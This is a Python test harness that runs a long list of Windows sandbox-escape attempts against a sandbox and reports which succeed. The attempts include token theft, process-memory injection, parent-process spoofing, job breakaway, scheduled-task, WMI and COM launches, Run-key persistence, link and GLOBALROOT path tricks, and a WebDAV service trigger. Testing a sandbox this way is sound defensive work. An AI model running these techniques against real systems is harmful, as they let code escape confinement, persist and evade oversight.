"""A hostile program for the test of the wall on Windows (tests/layers/commands/test_the_wall_on_windows.py): it tries every
way out that a program of the person's account has, and prints what came of each.

    python tools/xplat/winwall_attacks.py <a file of json: what it is aimed at>

Prints {"<attack>": "" when it worked, else why it did not}. The test runs it without the wall too: an attack that works
there and not behind the wall is what the wall held. It starts programs and asks Windows' services to, reaches for the
network and ends a program: only the test runs it, on a hosted computer, aimed at what the test made for it.
"""
from __future__ import annotations

import ctypes
import json
import os
import shutil
import socket
import subprocess
import sys
import time
import uuid
import winreg
from collections.abc import Callable
from ctypes import wintypes
from types import SimpleNamespace

ATTACKS: dict[str, Callable[[SimpleNamespace, str], object]] = {}
SECRET = "SECRETX"
QUIET = 0x08000000
GENERIC_READ, GENERIC_WRITE, DELETE, WRITE_DAC, WRITE_OWNER = 0x80000000, 0x40000000, 0x10000, 0x40000, 0x80000
MAXIMUM_ALLOWED, BACKUP, DELETE_ON_CLOSE = 0x02000000, 0x02000000, 0x04000000
NEW, ALWAYS, OPEN = 1, 2, 3
WEBDAV_TRIGGER = "22b6d684-fa63-4578-87c9-effcbe6643c7"

P, H, D, B, S = ctypes.c_void_p, wintypes.HANDLE, wintypes.DWORD, wintypes.BOOL, wintypes.LPCWSTR


def _dll(name: str, calls: dict) -> ctypes.WinDLL:
    dll = ctypes.WinDLL(name, use_last_error=True)
    for call, (args, result) in calls.items():
        function = getattr(dll, call)
        function.argtypes, function.restype = args, result
    return dll


k32 = _dll("kernel32", {
    "CreateFileW": ([S, D, D, P, D, D, H], H), "WriteFile": ([H, P, D, P, P], B), "CloseHandle": ([H], B),
    "OpenProcess": ([D, B, D], H), "OpenThread": ([D, B, D], H), "TerminateProcess": ([H, D], B),
    "WriteProcessMemory": ([H, P, P, ctypes.c_size_t, P], B), "ReadProcessMemory": ([H, P, P, ctypes.c_size_t, P], B),
    "DuplicateHandle": ([H, H, H, P, D, B, D], B), "GetCurrentProcess": ([], H),
    "OpenFileMappingW": ([D, B, S], H), "OpenEventW": ([D, B, S], H), "SetEvent": ([H], B),
    "GetShortPathNameW": ([S, wintypes.LPWSTR, D], D), "GetVolumePathNameW": ([S, wintypes.LPWSTR, D], B),
    "GetVolumeNameForVolumeMountPointW": ([S, wintypes.LPWSTR, D], B),
    "QueryDosDeviceW": ([S, wintypes.LPWSTR, D], D), "DefineDosDeviceW": ([D, S, S], B),
    "OpenFileById": ([H, P, D, D, P, D], H), "SetFileInformationByHandle": ([H, ctypes.c_int, P, D], B),
    "InitializeProcThreadAttributeList": ([P, D, D, P], B),
    "UpdateProcThreadAttribute": ([P, D, ctypes.c_size_t, P, ctypes.c_size_t, P, P], B),
    "CreateProcessW": ([S, wintypes.LPWSTR, P, P, B, D, P, S, P, P], B)})
adv = _dll("advapi32", {
    "OpenProcessToken": ([H, D, P], B), "DuplicateTokenEx": ([H, D, P, ctypes.c_int, ctypes.c_int, P], B),
    "SetThreadToken": ([P, H], B), "RevertToSelf": ([], B), "SetFileSecurityW": ([S, D, P], B),
    "ConvertStringSecurityDescriptorToSecurityDescriptorW": ([S, D, P, P], B),
    "CreateProcessWithLogonW": ([S, S, S, D, S, wintypes.LPWSTR, D, P, S, P, P], B),
    "CreateProcessWithTokenW": ([H, D, S, wintypes.LPWSTR, D, P, S, P, P], B),
    "EventRegister": ([P, P, P, P], D), "EventWrite": ([ctypes.c_uint64, P, D, P], D)})


def attack(function: Callable) -> Callable:
    """Each gets the target and a file of its own there, outside the folders it may write in."""
    ATTACKS[function.__name__] = function
    return function


def _ok(result):
    if not result or result == P(-1).value:
        raise ctypes.WinError(ctypes.get_last_error())
    return result


def _write(path: str, mode: str = "a") -> None:
    with open(path, mode, encoding="utf-8") as file:
        file.write("PWN")


def _read(path: str) -> None:
    with open(path, encoding="utf-8", errors="replace") as file:
        if SECRET not in file.read():
            raise OSError("read something else")


def _open(path: str, access: int, flags: int = 0, how: int = OPEN) -> int:
    return _ok(k32.CreateFileW(path, access, 7, None, how, flags, None))


def _write_by(path: str, access: int = GENERIC_WRITE, how: int = OPEN) -> None:
    done = D()
    _ok(k32.WriteFile(_open(path, access, how=how), b"PWN", 3, ctypes.byref(done), None))


def _run(*argv: str, wait: float = 60) -> None:
    done = subprocess.run(argv, capture_output=True, timeout=wait, creationflags=QUIET)
    if done.returncode:
        raise OSError(f"exit {done.returncode}: " + (done.stderr or done.stdout).decode("utf-8", "replace").strip()[-150:])


def _powershell(script: str) -> None:
    _run("powershell", "-NoProfile", "-NonInteractive", "-Command", "$ErrorActionPreference = 'Stop'; " + script)


def _came(path: str) -> None:
    """What another program was asked to write."""
    end = time.monotonic() + 8
    while not os.path.exists(path):
        if time.monotonic() > end:
            raise OSError("asked, and nothing was written")
        time.sleep(0.2)


def _writes(path: str) -> str:
    return f'cmd.exe /c echo PWN> "{path}"'


# ---------------------------------------------------------------- files


@attack
def appends(to, own):
    _write(own)


@attack
def overwrites(to, own):
    _write(own, "w")


@attack
def makes_a_file(to, own):
    _write(own + ".new", "x")


@attack
def deletes(to, own):
    os.unlink(own)


@attack
def deletes_on_close(to, own):
    k32.CloseHandle(_open(own, DELETE, DELETE_ON_CLOSE))


@attack
def renames(to, own):
    os.rename(own, own + ".renamed")


@attack
def replaces(to, own):
    mine = os.path.join(to.folder, "replacing")
    _write(mine)
    os.replace(mine, own)


@attack
def moves_it_in(to, own):
    os.rename(own, os.path.join(to.folder, "taken"))


@attack
def moves_one_out(to, own):
    mine = os.path.join(to.folder, "leaving")
    _write(mine)
    os.rename(mine, own + ".arrived")


@attack
def makes_a_folder(to, own):
    os.mkdir(own + ".folder")


@attack
def removes_a_folder(to, own):
    os.rmdir(to.empty)


@attack
def renames_the_folder_it_is_given(to, own):
    os.chdir(to.outside)
    os.rename(to.folder, to.folder + "-moved")
    os.rename(to.folder + "-moved", to.folder)


@attack
def sets_its_dates(to, own):
    os.utime(own, (1, 1))


@attack
def sets_its_attributes(to, own):
    os.chmod(own, 0o444)


@attack
def writes_a_second_stream(to, own):
    _write(own + ":more")


@attack
def sets_its_permissions(to, own):
    everyone = P()
    _ok(adv.ConvertStringSecurityDescriptorToSecurityDescriptorW("D:(A;;FA;;;WD)", 1, ctypes.byref(everyone), None))
    _ok(adv.SetFileSecurityW(own, 4, everyone))


@attack
def opens_it_for_its_permissions(to, own):
    _open(own, WRITE_DAC)


@attack
def opens_it_for_its_owner(to, own):
    _open(own, WRITE_OWNER)


@attack
def writes_by_all_it_is_allowed(to, own):
    _write_by(own, MAXIMUM_ALLOWED)


@attack
def writes_through_a_junction(to, own):
    link = os.path.join(to.folder, "junction")
    _run("cmd", "/c", "mklink", "/J", link, os.path.dirname(own))
    _write(os.path.join(link, os.path.basename(own)))


@attack
def writes_through_a_junction_that_was_there(to, own):
    _write(os.path.join(to.folder, "there", os.path.basename(own)))


@attack
def writes_through_a_symbolic_link(to, own):
    link = os.path.join(to.folder, "symbolic")
    os.symlink(own, link)
    _write(link)


@attack
def writes_through_a_hard_link(to, own):
    link = os.path.join(to.folder, "hard")
    os.link(own, link)
    _write(link)


@attack
def writes_by_its_short_name(to, own):
    short = ctypes.create_unicode_buffer(1000)
    _ok(k32.GetShortPathNameW(own, short, 1000))
    _write(short.value)


@attack
def writes_by_its_verbatim_name(to, own):
    _write_by("\\\\?\\" + own)


@attack
def writes_by_its_device_name(to, own):
    _write_by("\\\\.\\" + own)


@attack
def writes_by_its_volume(to, own):
    volume = ctypes.create_unicode_buffer(100)
    _ok(k32.GetVolumeNameForVolumeMountPointW(own[:3], volume, 100))
    _write_by(volume.value + own[3:])


def _from_the_root(path: str) -> str:
    """A path from the root of all names Windows keeps, by the name of its volume."""
    volume = ctypes.create_unicode_buffer(100)
    _ok(k32.GetVolumeNameForVolumeMountPointW(path[:3], volume, 100))
    return "\\\\?\\GLOBALROOT\\??\\" + volume.value.removeprefix("\\\\?\\") + path[3:]


@attack
def writes_by_its_volume_from_the_root(to, own):
    _write_by(_from_the_root(own))


@attack
def writes_by_its_disk(to, own):
    device = ctypes.create_unicode_buffer(1000)
    _ok(k32.QueryDosDeviceW(own[:2], device, 1000))
    _write_by("\\\\?\\GLOBALROOT" + device.value + own[2:])


@attack
def writes_by_a_drive_letter_of_its_own(to, own):
    _ok(k32.DefineDosDeviceW(0, "Q:", os.path.dirname(own)))
    try:
        _write("Q:\\" + os.path.basename(own))
    finally:
        k32.DefineDosDeviceW(2, "Q:", None)


@attack
def writes_by_its_number(to, own):
    class Id(ctypes.Structure):
        _fields_ = [("size", D), ("type", D), ("number", ctypes.c_ulonglong), ("more", ctypes.c_ulonglong)]
    number = Id(ctypes.sizeof(Id), 0, os.stat(own).st_ino, 0)
    handle = _ok(k32.OpenFileById(_open(to.folder, 0x80, BACKUP), ctypes.byref(number), GENERIC_WRITE, 7, None, 0))
    _ok(k32.WriteFile(handle, b"PWN", 3, ctypes.byref(D()), None))


@attack
def writes_beside_a_folder_it_may_list(to, own):
    """NtCreateFile by a name relative to a folder that was opened to be read."""
    class Name(ctypes.Structure):
        _fields_ = [("length", wintypes.USHORT), ("most", wintypes.USHORT), ("text", S)]

    class Attributes(ctypes.Structure):
        _fields_ = [("length", D), ("root", H), ("name", P), ("flags", D), ("descriptor", P), ("quality", P)]
    leaf = os.path.basename(own) + ".relative"
    name = Name(len(leaf) * 2, len(leaf) * 2, leaf)
    where = Attributes(ctypes.sizeof(Attributes), _open(os.path.dirname(own), 0x100001, BACKUP),
                       ctypes.cast(ctypes.byref(name), P), 0x40, None, None)
    handle, status = H(), (P * 2)()
    code = ctypes.WinDLL("ntdll").NtCreateFile(ctypes.byref(handle), D(GENERIC_WRITE | 0x100000), ctypes.byref(where),
                                               status, None, 0x80, 7, 2, 0x20, None, 0)
    if code:
        raise OSError(f"NtCreateFile {code & 0xFFFFFFFF:#x}")


@attack
def writes_by_this_computers_own_share(to, own):
    _write(f"\\\\localhost\\{own[0]}$" + own[2:])


def _writes_in(folder: str, by_volume: bool = False) -> Callable:
    def writes(to, own):
        path = os.path.join(folder, f"mibo-wall-{os.getpid()}")
        if by_volume:
            volume, root = ctypes.create_unicode_buffer(100), ctypes.create_unicode_buffer(1000)
            _ok(k32.GetVolumePathNameW(folder, root, 1000))
            _ok(k32.GetVolumeNameForVolumeMountPointW(root, volume, 100))
            path = volume.value + path[len(root.value):]
        _write(path)
        os.unlink(path)
    return writes


# ---------------------------------------------------------------- closed places


@attack
def reads_a_closed_place(to, own):
    _read(os.path.join(to.closed, "key"))


@attack
def reads_a_guarded_place(to, own):
    _read(os.path.join(to.guarded, "key"))


@attack
def reads_a_guarded_place_in_its_folder_renamed(to, own):
    os.rename(os.path.join(to.folder, "above"), os.path.join(to.folder, "renamed"))
    _read(os.path.join(to.folder, "renamed", "guarded", "key"))


@attack
def reads_a_closed_place_by_its_stream(to, own):
    _read(os.path.join(to.closed, "key::$DATA"))


@attack
def reads_a_closed_place_by_its_volume(to, own):
    volume = ctypes.create_unicode_buffer(100)
    _ok(k32.GetVolumeNameForVolumeMountPointW(to.closed[:3], volume, 100))
    _read(os.path.join(volume.value, to.closed[3:], "key"))


@attack
def reads_a_closed_place_by_its_volume_from_the_root(to, own):
    _read(os.path.join(_from_the_root(to.closed), "key"))


@attack
def reads_a_closed_place_by_its_short_name(to, own):
    if not to.closed_short:
        raise OSError("it has none")
    _read(os.path.join(to.closed_short, "key"))


@attack
def reads_a_closed_place_through_a_link(to, own):
    link = os.path.join(to.folder, "to-closed")
    os.symlink(to.closed, link, target_is_directory=True)
    _read(os.path.join(link, "key"))


# ---------------------------------------------------------------- the registry


def _sets(key: str) -> Callable:
    def sets(to, own):
        name = f"mibo-wall-{os.getpid()}"
        with winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, key, 0, winreg.KEY_WRITE) as opened:
            winreg.SetValueEx(opened, name, 0, winreg.REG_SZ, "")
            winreg.DeleteValue(opened, name)
    return sets


ATTACKS |= {"sets_what_starts_at_sign_in": _sets(r"Software\Microsoft\Windows\CurrentVersion\Run"),
            "sets_a_variable_for_all": _sets("Environment"), "sets_what_opens_a_file": _sets(r"Software\Classes\mibo-wall"),
            "makes_a_key": _sets(r"Software\mibo-wall"), "makes_a_low_key": _sets(r"Software\AppDataLow\mibo-wall")}


# ---------------------------------------------------------------- other programs


def _program(to, rights: int) -> int:
    return _ok(k32.OpenProcess(rights, False, to.program))


@attack
def reads_another_programs_memory(to, own):
    got = ctypes.create_string_buffer(len(SECRET))
    _ok(k32.ReadProcessMemory(_program(to, 0x10), to.memory, got, len(SECRET), None))
    if got.raw != SECRET.encode():
        raise OSError("read something else")


@attack
def writes_in_another_programs_memory(to, own):
    _ok(k32.WriteProcessMemory(_program(to, 0x28), to.memory, b"PWN", 3, None))


@attack
def takes_a_handle_from_another_program(to, own):
    taken = H()
    _ok(k32.DuplicateHandle(_program(to, 0x40), to.handle, k32.GetCurrentProcess(), ctypes.byref(taken), 0, False, 2))
    _ok(k32.WriteFile(taken, b"PWN", 3, ctypes.byref(D()), None))


@attack
def may_change_who_uses_another_program(to, own):
    _program(to, WRITE_DAC)


@attack
def may_change_another_programs_thread(to, own):
    _ok(k32.OpenThread(0x12, False, to.thread))


@attack
def starts_a_child_of_another_program(to, own):
    class Startup(ctypes.Structure):
        _fields_ = [("cb", D), ("names", P * 3), ("numbers", D * 8), ("show", D), ("more", P), ("streams", H * 3), ("list", P)]
    size = ctypes.c_size_t()
    k32.InitializeProcThreadAttributeList(None, 1, 0, ctypes.byref(size))
    attributes = ctypes.create_string_buffer(size.value)
    _ok(k32.InitializeProcThreadAttributeList(attributes, 1, 0, ctypes.byref(size)))
    parent = H(_program(to, 0x80))
    _ok(k32.UpdateProcThreadAttribute(attributes, 0, 0x20000, ctypes.byref(parent), ctypes.sizeof(parent), None, None))
    startup = Startup(cb=ctypes.sizeof(Startup), list=ctypes.cast(attributes, P))
    _ok(k32.CreateProcessW(None, ctypes.create_unicode_buffer(_writes(own + ".child")), None, None, False, 0x80000 | QUIET,
                           None, None, ctypes.byref(startup), (P * 4)()))
    _came(own + ".child")


def _token(to, rights: int) -> int:
    token = H()
    _ok(adv.OpenProcessToken(_program(to, 0x1000), rights, ctypes.byref(token)))
    return token


@attack
def puts_on_another_programs_token(to, own):
    copy = H()
    _ok(adv.DuplicateTokenEx(_token(to, 0xA), 0xC, None, 2, 2, ctypes.byref(copy)))
    _ok(adv.SetThreadToken(None, copy))
    try:
        _write(own)
    finally:
        adv.RevertToSelf()


@attack
def starts_with_another_programs_token(to, own):
    startup = (ctypes.c_byte * 104)(104)
    _ok(adv.CreateProcessWithTokenW(_token(to, 0xB), 0, None, ctypes.create_unicode_buffer(_writes(own + ".token")), QUIET,
                                    None, None, startup, (P * 4)()))
    _came(own + ".token")


@attack
def writes_to_another_programs_pipe(to, own):
    _write_by(to.pipe)


@attack
def writes_to_another_programs_shared_memory(to, own):
    _ok(k32.OpenFileMappingW(2, False, to.section))


@attack
def sets_another_programs_event(to, own):
    _ok(k32.SetEvent(_ok(k32.OpenEventW(2, False, to.event))))


# ---------------------------------------------------------------- starts by others


@attack
def asks_wmi_to_start(to, own):
    _powershell("$hidden = ([wmiclass]'Win32_ProcessStartup').CreateInstance(); $hidden.ShowWindow = 0; "
                f"$r = ([wmiclass]'Win32_Process').Create('{_writes(own + '.wmi')}', $null, $hidden); "
                "if ($r.ReturnValue) { throw $r.ReturnValue }")
    _came(own + ".wmi")


@attack
def asks_the_second_sign_in_to_start(to, own):
    startup = (ctypes.c_byte * 104)(104)
    _ok(adv.CreateProcessWithLogonW("nobody", ".", "x", 2, None, ctypes.create_unicode_buffer(_writes(own + ".logon")), QUIET,
                                    None, None, startup, (P * 4)()))
    _came(own + ".logon")


@attack
def asks_the_task_scheduler_to_start(to, own):
    name = f"mibo-wall-{os.getpid()}"
    _run("schtasks", "/create", "/f", "/sc", "once", "/st", "23:59", "/tn", name, "/tr",
         f"cmd /c echo PWN> {own}.task")
    try:
        _run("schtasks", "/run", "/tn", name)
        _came(own + ".task")
    finally:
        _run("schtasks", "/delete", "/f", "/tn", name)


@attack
def asks_the_task_schedulers_objects_to_start(to, own):
    name = f"mibo-wall-com-{os.getpid()}"
    _powershell("$s = New-Object -ComObject Schedule.Service; $s.Connect(); $d = $s.NewTask(0); $a = $d.Actions.Create(0); "
                f"$a.Path = 'cmd.exe'; $a.Arguments = '/c echo PWN> \"{own}.taskcom\"'; $f = $s.GetFolder('\\'); "
                f"$t = $f.RegisterTaskDefinition('{name}', $d, 6, $null, $null, 3); $null = $t.Run($null); "
                f"Start-Sleep 3; $f.DeleteTask('{name}', 0)")
    _came(own + ".taskcom")


@attack
def asks_explorer_to_start(to, own):
    script = os.path.join(to.folder, "by-explorer.cmd")
    with open(script, "w", encoding="utf-8") as file:
        file.write(f'@echo PWN> "{own}.explorer"\n')
    subprocess.run(["explorer.exe", script], timeout=30, creationflags=QUIET)
    _came(own + ".explorer")


@attack
def asks_explorers_objects_to_start(to, own):
    _powershell("$w = [Activator]::CreateInstance([type]::GetTypeFromCLSID('9BA05972-F6A8-11CF-A442-00A0C90A8F39')); "
                f"$w.Item(0).Document.Application.ShellExecute('cmd.exe', '/c echo PWN> \"{own}.shell\"', '', 'open', 0)")
    _came(own + ".shell")


@attack
def asks_for_a_service(to, own):
    name = f"mibo-wall-{os.getpid()}"
    _run("sc", "create", name, "binPath=", "cmd /c echo")
    _run("sc", "delete", name)


@attack
def asks_bits_to_fetch(to, own):
    _run("bitsadmin", "/transfer", "mibo-wall", "/priority", "foreground", to.web + "bits", own + ".bits")
    _came(own + ".bits")


@attack
def leaves_its_job(to, own):
    """A child outside the job, which would go on after it."""
    startup = (ctypes.c_byte * 104)(104)
    _ok(k32.CreateProcessW(None, ctypes.create_unicode_buffer("cmd /c exit"), None, None, False, 0x01000000 | QUIET, None,
                           None, startup, (P * 4)()))


@attack
def writes_by_a_child_outside_its_job(to, own):
    startup = (ctypes.c_byte * 104)(104)
    _ok(k32.CreateProcessW(None, ctypes.create_unicode_buffer(_writes(own + ".breakaway")), None, None, False,
                           0x01000000 | QUIET, None, None, startup, (P * 4)()))
    _came(own + ".breakaway")


# ---------------------------------------------------------------- the network


@attack
def connects_to_this_computer(to, own):
    socket.create_connection(("127.0.0.1", to.port), 5).close()


@attack
def connects_to_this_computer_by_its_sixth_version(to, own):
    socket.create_connection(("::1", to.port6), 5).close()


@attack
def connects_to_this_computers_own_address(to, own):
    socket.create_connection((to.address, to.wide), 5).close()


@attack
def sends_a_packet_to_this_computer(to, own):
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sending:
        sending.settimeout(5)
        sending.sendto(b"PWN", ("127.0.0.1", to.udp))
        sending.recv(10)


@attack
def connects_to_a_socket_file(to, own):
    ws = ctypes.WinDLL("ws2_32", use_last_error=True)
    ws.socket.restype = ws_socket = ctypes.c_size_t
    ws.connect.argtypes = [ws_socket, P, ctypes.c_int]
    where = (b"\x01\x00" + to.socket_file.encode()).ljust(110, b"\0")
    if ws.connect(ws.socket(1, 1, 0), where, 110):
        raise ctypes.WinError(ws.WSAGetLastError())


@attack
def connects_out(to, own):
    socket.create_connection(("1.1.1.1", 443), 8).close()


@attack
def asks_a_name_server(to, own):
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as asking:
        asking.settimeout(5)
        asking.sendto(bytes.fromhex("123401000001000000000000076578616d706c6503636f6d0000010001"), ("1.1.1.1", 53))
        asking.recv(512)


@attack
def looks_a_name_up(to, own):
    socket.getaddrinfo("example.com", 443)


@attack
def pings_this_computer(to, own):
    _run("ping", "-n", "1", "-w", "3000", "127.0.0.1")


@attack
def fetches_by_windows_own_program(to, own):
    _run("curl.exe", "-sS", "-m", "10", "-o", "NUL", to.web + "curl")


@attack
def fetches_by_windows_own_library(to, own):
    _powershell(f"$null = Invoke-WebRequest -UseBasicParsing {to.web}iwr")


@attack
def opens_a_webdav_folder(to, own):
    """The WebClient service, which the test starts first, asks the host for such a path (microsoft/mxc, issue 1930)."""
    os.path.exists(f"\\\\localhost@{to.dav['opens_a_webdav_folder']}\\{SECRET}\\x")


@attack
def opens_a_webdav_folder_by_its_device(to, own):
    os.path.exists(f"\\\\?\\GLOBALROOT\\Device\\Mup\\localhost@{to.dav['opens_a_webdav_folder_by_its_device']}\\{SECRET}\\x")


@attack
def starts_the_webdav_service(to, own):
    start_webdav()


def start_webdav() -> None:
    """The event the service starts by (sc qtriggerinfo webclient), which any program may write."""
    provider = ctypes.create_string_buffer(uuid.UUID(WEBDAV_TRIGGER).bytes_le, 16)
    session = ctypes.c_uint64()
    code = adv.EventRegister(provider, None, None, ctypes.byref(session)) or adv.EventWrite(session, bytes(16), 0, None)
    if code:
        raise ctypes.WinError(code)


# Last, since nothing can be aimed at the program after it.
def ends_another_program(to, own):
    _ok(k32.TerminateProcess(_program(to, 1), 1))


def stand_in(folder: str) -> None:
    """Another program of the person's, with Windows' own permissions on all it makes: prints what it is found by."""
    import msvcrt
    name = f"mibo-wall-{os.getpid()}"
    k32.CreateNamedPipeW.restype = k32.CreateFileMappingW.restype = k32.CreateEventW.restype = H
    pipe = f"\\\\.\\pipe\\{name}"
    memory = ctypes.create_string_buffer(SECRET.encode())
    ws = ctypes.WinDLL("ws2_32")
    ws.WSAStartup(0x202, ctypes.create_string_buffer(500))
    ws.socket.restype = ctypes.c_size_t
    ws.bind.argtypes, ws.listen.argtypes = [ctypes.c_size_t, P, ctypes.c_int], [ctypes.c_size_t, ctypes.c_int]
    listening = ws.socket(1, 1, 0)
    socket_file = os.path.join(folder, "s")
    ws.bind(listening, (b"\x01\x00" + socket_file.encode()).ljust(110, b"\0"), 110)
    ws.listen(listening, 5)
    with open(os.path.join(folder, "held"), "w", encoding="utf-8") as held:
        made = [_ok(k32.CreateNamedPipeW(pipe, 3, 0, 8, 512, 512, 0, None)),
                _ok(k32.CreateFileMappingW(P(-1), None, 4, 0, 4096, f"Local\\{name}-memory")),
                _ok(k32.CreateEventW(None, True, False, f"Local\\{name}-event"))]
        print(json.dumps({"program": os.getpid(), "thread": k32.GetCurrentThreadId(), "memory": ctypes.addressof(memory),
                          "handle": msvcrt.get_osfhandle(held.fileno()), "pipe": pipe, "section": f"Local\\{name}-memory",
                          "event": f"Local\\{name}-event", "socket_file": socket_file, "made": len(made)}), flush=True)
        sys.stdin.read()


def main() -> None:
    if sys.argv[1] == "--stand-in":
        stand_in(sys.argv[2])
        return
    with open(sys.argv[1], encoding="utf-8") as file:
        to = SimpleNamespace(**json.load(file))
    for name, path in to.places.items():
        ATTACKS[f"writes_in_{name}"] = _writes_in(path)
        ATTACKS[f"writes_in_{name}_by_its_volume"] = _writes_in(path, by_volume=True)
    attack(ends_another_program)
    came = {}
    for name, function in ATTACKS.items():
        try:
            function(to, os.path.join(to.outside, name))
            came[name] = ""
        except (OSError, subprocess.SubprocessError, shutil.Error) as e:
            came[name] = f"{type(e).__name__}: {e}"[:300]
    print(json.dumps(came))


if __name__ == "__main__":
    main()
